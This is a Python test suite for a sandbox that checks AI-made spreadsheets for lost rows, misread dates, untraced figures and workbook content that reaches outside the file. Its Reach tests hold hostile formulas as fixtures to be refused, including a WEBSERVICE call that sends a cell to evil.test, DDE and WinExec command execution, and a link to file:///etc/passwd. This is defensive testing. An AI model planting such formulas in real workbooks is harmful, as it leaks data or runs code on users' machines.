"""The box's own checks, run inside the image (LibreOffice and openpyxl are there):

  docker run --rm --network none -v "$PWD/apps/file-box/tests:/tests:ro" ss-file-box:dev python -m unittest discover -s /tests -v

Fixtures come from the file-sandbox spike: messy.xlsx (x6-clean-messy: 40 orders, a subtotal row, notes, mixed dates),
gsk-results.txt (x1-gsk-statement: a results filing as PDF text) and sales.csv (x5: 1,500 rows, ISO dates)."""
import datetime, pathlib, shutil, sys, tempfile, unittest

sys.path.insert(0, "/opt/box")
_local_box = pathlib.Path(__file__).resolve().parents[1] / "box"
if _local_box.is_dir():
    sys.path.append(str(_local_box))
from openpyxl import Workbook, load_workbook  # noqa: E402
import records, dates, xlsx_checks  # noqa: E402
from nums import cell_number, tables  # noqa: E402

FIX = pathlib.Path(__file__).parent / "fixtures"


def indir(*names):
    d = pathlib.Path(tempfile.mkdtemp())
    for n in names:
        shutil.copy(FIX / n, d / n)
    return d


def collect(fn, *args, **kw):
    problems = []
    details = fn(*args, lambda check, msg, **k: problems.append((check, msg)), **kw)
    return problems, details


# The subtotal messy.xlsx states, as the model declares it in stated_totals.json (records reads totals from there).
MESSY_DECLARED = [{"what": "Subtotal (first 20 orders)", "value": 2014058.46, "input": "messy.xlsx"}]


MESSY_ORDERS = None


def messy_orders():
    """The 40 orders of messy.xlsx as a clean analyst would write them: real numbers, real dates."""
    global MESSY_ORDERS
    if MESSY_ORDERS is None:
        _, rows = tables(FIX / "messy.xlsx")[0]
        out = []
        for r in rows:
            if isinstance(r[0], str) and r[0].startswith("SO-"):
                out.append([r[0], r[1], r[2].strip(), cell_number(r[3]), cell_number(r[4]), r[5].strip().title()])
        MESSY_ORDERS = out
    return [list(r) for r in MESSY_ORDERS]


def parse_date(v):
    if isinstance(v, datetime.datetime):
        return v
    for fmt in ("%Y-%m-%d", "%d/%m/%Y", "%d %b %Y", "%b %d, %Y"):
        try:
            return datetime.datetime.strptime(v, fmt)
        except ValueError:
            pass
    raise ValueError(v)


def book(rows, header=("Order No", "Order Date", "Customer", "Net Amount", "Tax", "Status")):
    wb = Workbook()
    ws = wb.active
    ws.title = "Orders"
    ws.append(list(header))
    for r in rows:
        ws.append(r)
    path = pathlib.Path(tempfile.mkdtemp()) / "out.xlsx"
    wb.save(path)
    return load_workbook(path)


class Records(unittest.TestCase):
    def test_all_forty_orders_once_is_clean(self):
        rows = [[r[0], parse_date(r[1]), *r[2:]] for r in messy_orders()]
        self.assertEqual(len(rows), 40)
        problems, report = collect(records.check, book(rows), indir("messy.xlsx"), declared=MESSY_DECLARED)
        self.assertEqual(problems, [])
        self.assertEqual(report[0]["found"], 40)

    def test_total_written_over_two_orders_is_caught(self):
        rows = [[r[0], parse_date(r[1]), *r[2:]] for r in messy_orders()]
        # The spike's failure: a subtotal row written over data rows, so two orders are lost.
        del rows[20:22]
        rows.insert(20, ["", None, "", 2014058.46, None, ""])
        problems, report = collect(records.check, book(rows), indir("messy.xlsx"), declared=MESSY_DECLARED)
        msgs = " ".join(m for _, m in problems)
        self.assertIn("2 of the 40 data rows", msgs)
        self.assertIn("so-1021", msgs)
        self.assertIn("total row", msgs)
        self.assertEqual(report[0]["missing"], 2)

    def test_a_repeated_order_is_caught(self):
        rows = [[r[0], parse_date(r[1]), *r[2:]] for r in messy_orders()]
        rows.append(list(rows[5]))
        problems, _ = collect(records.check, book(rows), indir("messy.xlsx"), declared=MESSY_DECLARED)
        self.assertTrue(any("repeat a data row" in m for _, m in problems), problems)

    def test_csv_rows(self):
        _, rows = tables(FIX / "sales.csv")[0]
        data = [[datetime.datetime.strptime(r[0], "%Y-%m-%d"), r[1], r[2], int(r[3]), float(r[4])] for r in rows[1:] if r]
        wb = book(data, header=("Date", "Region", "Product", "Units", "Revenue"))
        problems, report = collect(records.check, wb, indir("sales.csv"))
        self.assertEqual(problems, [])
        self.assertEqual(report[0]["found"], len(data))


class SpikeOutput(unittest.TestCase):
    def test_the_spike_rerun_failures_are_caught(self):
        """x6's last rerun passed the spike's checks yet lost two orders and read ISO dates day-first."""
        wb = load_workbook(FIX / "x6-model-output.xlsx")
        problems, report = collect(records.check, wb, indir("messy.xlsx"), declared=MESSY_DECLARED)
        self.assertEqual(report[0]["missing"], 2)
        self.assertIn("so-1021", problems[0][1])
        problems, report = collect(dates.check, wb, indir("messy.xlsx"))
        self.assertEqual(report["day_first"], 3)


class Dates(unittest.TestCase):
    def test_iso_read_day_first_is_caught(self):
        rows = [[r[0], parse_date(r[1]), *r[2:]] for r in messy_orders()]
        # SO-1005 is 2025-08-02 in the input; read day-first it becomes 8 February 2025.
        i = next(k for k, r in enumerate(rows) if r[0] == "SO-1005")
        rows[i][1] = datetime.datetime(2025, 2, 8)
        problems, report = collect(dates.check, book(rows), indir("messy.xlsx"))
        self.assertTrue(any("read day-first" in m and "2025-02-08" in m for _, m in problems), problems)

    def test_correct_dates_are_clean(self):
        rows = [[r[0], parse_date(r[1]), *r[2:]] for r in messy_orders()]
        problems, report = collect(dates.check, book(rows), indir("messy.xlsx"))
        self.assertEqual(problems, [])
        self.assertEqual(report["period"], ["2025-03-01", "2026-04-30"])

    def test_date_outside_the_period_is_caught(self):
        rows = [[r[0], parse_date(r[1]), *r[2:]] for r in messy_orders()]
        rows[0][1] = datetime.datetime(1925, 9, 13)
        problems, _ = collect(dates.check, book(rows), indir("messy.xlsx"))
        self.assertTrue(any("fall outside the dates" in m for _, m in problems), problems)

    def test_date_as_text_is_caught(self):
        rows = [[r[0], parse_date(r[1]), *r[2:]] for r in messy_orders()]
        rows[3][1] = "2025-04-20"
        problems, _ = collect(dates.check, book(rows), indir("messy.xlsx"))
        self.assertTrue(any("stored as text" in m for _, m in problems), problems)

    def test_csv_iso_dates(self):
        _, rows = tables(FIX / "sales.csv")[0]
        data = [[datetime.datetime.strptime(r[0], "%Y-%m-%d"), r[1], r[2], int(r[3]), float(r[4])] for r in rows[1:] if r]
        good, _ = collect(dates.check, book(data, header=("Date", "Region", "Product", "Units", "Revenue")), indir("sales.csv"))
        self.assertEqual(good, [])
        bad = [list(r) for r in data]
        bad = [[datetime.datetime(r[0].year, r[0].day, r[0].month) if r[0].day <= 12 else r[0], *r[1:]] for r in bad]
        problems, _ = collect(dates.check, book(bad, header=("Date", "Region", "Product", "Units", "Revenue")), indir("sales.csv"))
        self.assertTrue(any("read day-first" in m for _, m in problems), problems)


class Excel(unittest.TestCase):
    def test_full_check_on_the_spike_statement(self):
        """x1: the model's P&L from the GSK filing. The whole check runs (recalc included) and returns details."""
        problems = []
        details = xlsx_checks.check(str(FIX / "x1-model-output.xlsx"), str(indir("gsk-results.txt")), problems,
                                    lambda c, m, **k: problems.append({"check": c, "message": m}))
        self.assertIn("ties", details)
        # No stated_totals.json from the model: the checks ask for it (code no longer decides what is a total).
        self.assertEqual(details["ties"]["declared"], "missing")
        self.assertTrue(any(p["check"] == "stated_totals" for p in problems), problems)
        self.assertGreater(details["formulas"], 0)
        self.assertFalse(any(p["check"] == "open" for p in problems), problems)

    def test_untraced_figure_is_named_and_assumptions_are_not(self):
        wb = Workbook()
        ws = wb.active
        ws.title = "Model"
        ws.append(["What", "Value", "Notes"])
        ws.append(["Income FY26 (Rs lakh)", 379020, "from the filing"])
        ws.append(["Made up", 271828.18, ""])
        ws.append(["Growth", 0.0731, "calculated"])
        inp = wb.create_sheet("Inputs")
        inp.append(["Assumption", "Value"])
        inp.append(["Growth next year", 0.1234])
        from openpyxl.styles import Font
        inp["B2"].font = Font(color="0000FF")
        path = pathlib.Path(tempfile.mkdtemp()) / "m.xlsx"
        wb.save(path)
        res = xlsx_checks.trace(load_workbook(path), str(indir("gsk-results.txt")))
        where = [u["where"] for u in res["untraced"]]
        self.assertEqual(where, ["Model!B3"])
        self.assertEqual(res["untraced"][0]["label"], "Made up")

    def test_an_input_the_sources_sheet_labels_assumption_is_not_untraced(self):
        """CEO, 22 Oct: an unsourced input is labelled "Assumption" on the Sources sheet, never removed. A formula is
        never checked."""
        wb = Workbook()
        ws = wb.active
        ws.title = "P&L"
        ws.append(["What", "Value"])
        ws.append(["Made up", 271828.18])
        ws.append(["Also made up", 314159.26])
        ws.append(["Sum", "=B2+B3"])
        src = wb.create_sheet("Sources")
        src.append(["Cell", "Source"])
        src.append(["P&L!B2", "Assumption: the analyst's own figure"])
        path = pathlib.Path(tempfile.mkdtemp()) / "m.xlsx"
        wb.save(path)
        res = xlsx_checks.trace(load_workbook(path), str(indir("gsk-results.txt")))
        self.assertEqual([u["where"] for u in res["untraced"]], ["P&L!B3"])
        self.assertEqual(res["assumptions"], 1)

    def test_a_bare_assumption_on_one_sheet_does_not_exempt_another(self):
        """A label with no sheet name exempts that cell on the sheet that wrote it, not the same cell everywhere."""
        wb = Workbook()
        a = wb.active
        a.title = "A"
        a.append(["What", "Value"])
        a.append(["Made up", 271828.18])
        b = wb.create_sheet("B")
        b.append(["What", "Value"])
        b.append(["Also made up", 314159.26])
        src = wb.create_sheet("Sources")
        src.append(["Cell", "Source"])
        src.append(["B2", "Assumption"])
        path = pathlib.Path(tempfile.mkdtemp()) / "m.xlsx"
        wb.save(path)
        res = xlsx_checks.trace(load_workbook(path), str(indir("gsk-results.txt")))
        where = [u["where"] for u in res["untraced"]]
        self.assertIn("A!B2", where)
        self.assertIn("B!B2", where)

    def test_a_figure_in_the_answer_traces_however_it_is_written(self):
        """A figure the input prints with a space for thousands (33 160), with a decimal comma (34,2) or rounded in the
        answer ("SEK 33.2 billion") is traced; one that is in no input is still named."""
        d = pathlib.Path(tempfile.mkdtemp())
        (d / "answer.md").write_text(
            "Orders received were SEK 33.2 billion [1], up from 31.5 billion. Operating margin 21,3 % in Q3.\n", encoding="utf-8")
        (d / "source-1.txt").write_text(
            "Orders received 33\u00a0160 MSEK (31 489 last year). Revenues 1 234 567,89 TSEK.\n", encoding="utf-8")
        wb = Workbook()
        ws = wb.active
        ws.title = "Facts"
        ws.append(["What", "Value (MSEK)", "Notes"])
        ws.append(["Orders received", 33160, ""])
        ws.append(["Orders received last year", 31489, ""])
        ws.append(["Orders in the answer, rounded", 33200, ""])
        ws.append(["Revenues (TSEK)", 1234567.89, ""])
        ws.append(["Operating margin", 21.3, ""])
        ws.append(["Made up", 48213, ""])
        path = pathlib.Path(tempfile.mkdtemp()) / "m.xlsx"
        wb.save(path)
        res = xlsx_checks.trace(load_workbook(path), str(d))
        self.assertEqual([u["where"] for u in res["untraced"]], ["Facts!B7"], res["untraced"])
        self.assertEqual(res["untraced"][0]["label"], "Made up Value (MSEK)")


class Reach(unittest.TestCase):
    """Nothing in the workbook may reach outside it when the analyst opens it."""

    SOURCE = "https://india-pharma.gsk.com/media/dqxf3sod/q4fy26-standalone-results.pdf"

    def run_reach(self, formulas=(), links=(), names=(), parts=()):
        import reach, zipfile
        from openpyxl.workbook.defined_name import DefinedName
        wb = Workbook()
        ws = wb.active
        ws.title = "Model"
        ws["A1"], ws["B1"] = "What", "Value"
        for i, f in enumerate(formulas, start=2):
            ws.cell(i, 2).value = f
        for i, t in enumerate(links, start=2):
            ws.cell(i, 4).value = "link"
            ws.cell(i, 4).hyperlink = t
        for n, text in names:
            dn = DefinedName(n, attr_text=text)
            try:
                wb.defined_names[n] = dn
            except TypeError:
                wb.defined_names.append(dn)
        path = pathlib.Path(tempfile.mkdtemp()) / "r.xlsx"
        wb.save(path)
        if parts:
            with zipfile.ZipFile(path, "a") as z:
                for name in parts:
                    z.writestr(name, "<x/>")
        problems = []
        reach.check(str(path), load_workbook(path), str(indir("gsk-results.txt")), lambda c, m, **k: problems.append(m))
        return problems

    def test_a_clean_model_passes(self):
        self.assertEqual(self.run_reach(
            formulas=["=SUM(B5:B9)", "=Facts!C4-Facts!C5", "=SUM(Table1[Revenue])",
                      f'=HYPERLINK("{self.SOURCE}","Source")', "=IFERROR(B3/B4,0)"],
            links=[self.SOURCE, "#Facts!A1"]), [])

    def test_functions_that_fetch_are_refused(self):
        for f in ['=WEBSERVICE("https://evil.test/?d="&B2)', '=FILTERXML(B3,"//a")', '=RTD("x",,"y")',
                  '=CALL("Kernel32","WinExec","JCJ","calc",0)', '=REGISTER.ID("a","b")', '=_xlfn.IMAGE("https://x.test/a.png")',
                  '=IMPORTDATA("https://x.test/a.csv")', '=_xlfn.STOCKHISTORY("MSFT",1)']:
            with self.subTest(f=f):
                problems = self.run_reach(formulas=[f])
                self.assertTrue(problems and "reaches outside" in problems[0], problems)

    def test_dde_and_other_workbooks_are_refused(self):
        for f in ["=cmd|'/c calc'!A0", "='[Budget.xlsx]Sheet1'!A1", "=[1]Sheet1!A1+2", "=SUM([Other.xlsx]Data!B2:B9)",
                  r"='C:\Users\x\[a.xlsx]S'!A1", r"='\\server\share\[a.xlsx]S'!A1"]:
            with self.subTest(f=f):
                self.assertTrue(self.run_reach(formulas=[f]), f)

    def test_links_go_only_to_the_sources(self):
        for f in ['=HYPERLINK("https://evil.test/x","Source")', '=HYPERLINK("file:///etc/passwd")',
                  r'=HYPERLINK("\\server\share\x")','=HYPERLINK(B9)', '=HYPERLINK("http://evil.test/"&B2)']:
            with self.subTest(f=f):
                problems = self.run_reach(formulas=[f])
                self.assertTrue(problems, f)
        for t in ["https://evil.test/x", "file:///C:/x.xlsx", r"\\server\share\x.xlsx"]:
            with self.subTest(link=t):
                self.assertTrue(self.run_reach(links=[t]), t)

    def test_connections_query_tables_and_names_are_refused(self):
        self.assertTrue(any("data connection" in p for p in self.run_reach(parts=["xl/connections.xml"])))
        self.assertTrue(any("query table" in p for p in self.run_reach(parts=["xl/queryTables/queryTable1.xml"])))
        self.assertTrue(any("another workbook" in p for p in self.run_reach(parts=["xl/externalLinks/externalLink1.xml"])))
        self.assertTrue(self.run_reach(names=[("feed", 'WEBSERVICE("https://evil.test")')]))


if __name__ == "__main__":
    unittest.main()
